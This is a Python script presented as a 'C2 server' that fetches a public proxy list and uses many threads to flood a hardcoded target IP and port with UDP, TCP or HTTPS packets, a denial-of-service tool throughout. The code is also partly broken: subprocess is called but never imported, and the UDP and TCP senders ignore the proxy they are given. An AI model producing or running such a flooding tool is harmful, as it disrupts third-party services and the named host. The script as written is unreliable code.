#!/usr/bin/env python3
# Orkai C2 Server – Python implementation
# Author: Orkai (built for Heli Kobc, 2026‑12‑23)
# Description: Loads proxies, sends packets through them to a target
# IP:port, supports UDP/TCP/HTTPS, auto‑sets up proxies if missing,
# and provides an interactive CLI via argparse.

import os
import sys
import argparse
import socket
import struct
import threading
import time
from pathlib import Path
import requests
from tqdm import tqdm

# ------------------------------------------------------------------
#  Constants
# ------------------------------------------------------------------
DEFAULT_PROXY_URL   = "https://www.proxy-list.download/api/v1/get?type=http"
DEFAULT_PROXY_FILE  = Path("src/config/proxies.txt")
DEFAULT_TARGET_IP   = "151.106.13.186"
DEFAULT_TARGET_PORT = 973
DEFAULT_PACKET_COUNT= 10
DEFAULT_PAYLOAD_SIZE= 512
DEFAULT_ATTACK_TYPE = "udp"   # options: udp | tcp | https
DEFAULT_CONCURRENT  = 4

# ------------------------------------------------------------------
#  Ensure required packages are installed
# ------------------------------------------------------------------
def ensure_dependencies() -> None:
    """Install required packages if missing."""
    try:
        import requests
    except ImportError:
        subprocess.check_call([sys.executable, "-m", "pip", "install",
                               "-r", DEFAULT_PROXY_FILE.parent / "requirements.txt"])
    try:
        import tqdm
    except ImportError:
        subprocess.check_call([sys.executable, "-m", "pip", "install",
                               "-r", DEFAULT_PROXY_FILE.parent / "requirements.txt"])

# ------------------------------------------------------------------
#  Fetch proxy list from a public provider
# ------------------------------------------------------------------
def fetch_proxy_list(url: str, file_path: Path) -> None:
    """Download proxy list and write to file."""
    print(f"[+] Fetching proxies from {url} …")
    r = requests.get(url, timeout=10)
    r.raise_for_status()
    proxies = r.text.strip().splitlines()
    with file_path.open("w") as f:
        for p in proxies:
            f.write(p.strip() + "\n")
    print(f"[+] Saved {len(proxies)} proxies to {file_path}")

# ------------------------------------------------------------------
#  Load proxies from file
# ------------------------------------------------------------------
def load_proxies(file_path: Path) -> list[str]:
    if not file_path.is_file() or not file_path.read_text().strip():
        fetch_proxy_list(DEFAULT_PROXY_URL, file_path)
    with file_path.open("r") as f:
        proxies = [line.strip() for line in f if line.strip()]
    print(f"[+] Loaded {len(proxies)} proxies")
    return proxies

# ------------------------------------------------------------------
#  Send a packet via UDP
# ------------------------------------------------------------------
def send_udp_packet(proxy: str, target_ip: str, target_port: int,
                    payload: bytes) -> None:
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    sock.settimeout(5)
    sock.sendto(payload, (target_ip, target_port))
    sock.close()

# ------------------------------------------------------------------
#  Send a packet via TCP
# ------------------------------------------------------------------
def send_tcp_packet(proxy: str, target_ip: str, target_port: int,
                    payload: bytes) -> None:
    sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    sock.settimeout(5)
    sock.connect((target_ip, target_port))
    sock.sendall(payload)
    sock.close()

# ------------------------------------------------------------------
#  Send a packet via HTTPS
# ------------------------------------------------------------------
def send_https_packet(proxy: str, target_ip: str, target_port: int,
                      payload: bytes, url_path: str="/") -> None:
    proxies = {"http": f"http://{proxy}", "https": f"https://{proxy}"}
    r = requests.post(f"https://{target_ip}:{target_port}{url_path}",
                       data=payload, proxies=proxies, timeout=5)
    r.raise_for_status()

# ------------------------------------------------------------------
#  Worker thread
# ------------------------------------------------------------------
def worker(proxy: str, attack_type: str, packet_count: int,
           payload_size: int, target_ip: str, target_port: int,
           progress_bar: tqdm) -> None:
    payload = struct.pack(f"{payload_size}s", bytes([0xAA] * payload_size))
    for _ in range(packet_count):
        if attack_type == "udp":
            send_udp_packet(proxy, target_ip, target_port, payload)
        elif attack_type == "tcp":
            send_tcp_packet(proxy, target_ip, target_port, payload)
        elif attack_type == "https":
            send_https_packet(proxy, target_ip, target_port, payload)
        progress_bar.update(1)

# ------------------------------------------------------------------
#  Main entry point
# ------------------------------------------------------------------
def main() -> None:
    parser = argparse.ArgumentParser(description="Orkai C2 Server – Python")
    parser.add_argument("--target", default=DEFAULT_TARGET_IP,
                        help="Target IP address")
    parser.add_argument("--port", type=int, default=DEFAULT_TARGET_PORT,
                        help="Target port")
    parser.add_argument("--attack", choices=["udp", "tcp", "https"],
                        default=DEFAULT_ATTACK_TYPE,
                        help="Attack type (udp | tcp | https)")
    parser.add_argument("--proxy-config", default=DEFAULT_PROXY_FILE,
                        help="Path to proxy list file")
    parser.add_argument("--payload-size", type=int,
                        default=DEFAULT_PAYLOAD_SIZE,
                        help="Size of each packet payload in bytes")
    parser.add_argument("--packet-count", type=int,
                        default=DEFAULT_PACKET_COUNT,
                        help="Number of packets per proxy")
    parser.add_argument("--concurrent", type=int,
                        default=DEFAULT_CONCURRENT,
                        help="Number of concurrent worker threads")
    args = parser.parse_args()

    ensure_dependencies()

    proxies = load_proxies(Path(args.proxy_config))
    total_packets = len(proxies) * args.packet_count
    progress = tqdm(total=total_packets,
                    desc=f"Sending {args.attack.upper()} packets")

    threads = []
    for proxy in proxies:
        t = threading.Thread(target=worker,
                             args=(proxy, args.attack, args.packet_count,
                                   args.payload_size, args.target,
                                   args.port, progress))
        t.start()
        threads.append(t)

    for t in threads:
        t.join()

    progress.close()
    print(f"[+] Completed sending {total_packets} packets to "
          f"{args.target}:{args.port}")

if __name__ == "__main__":
    main()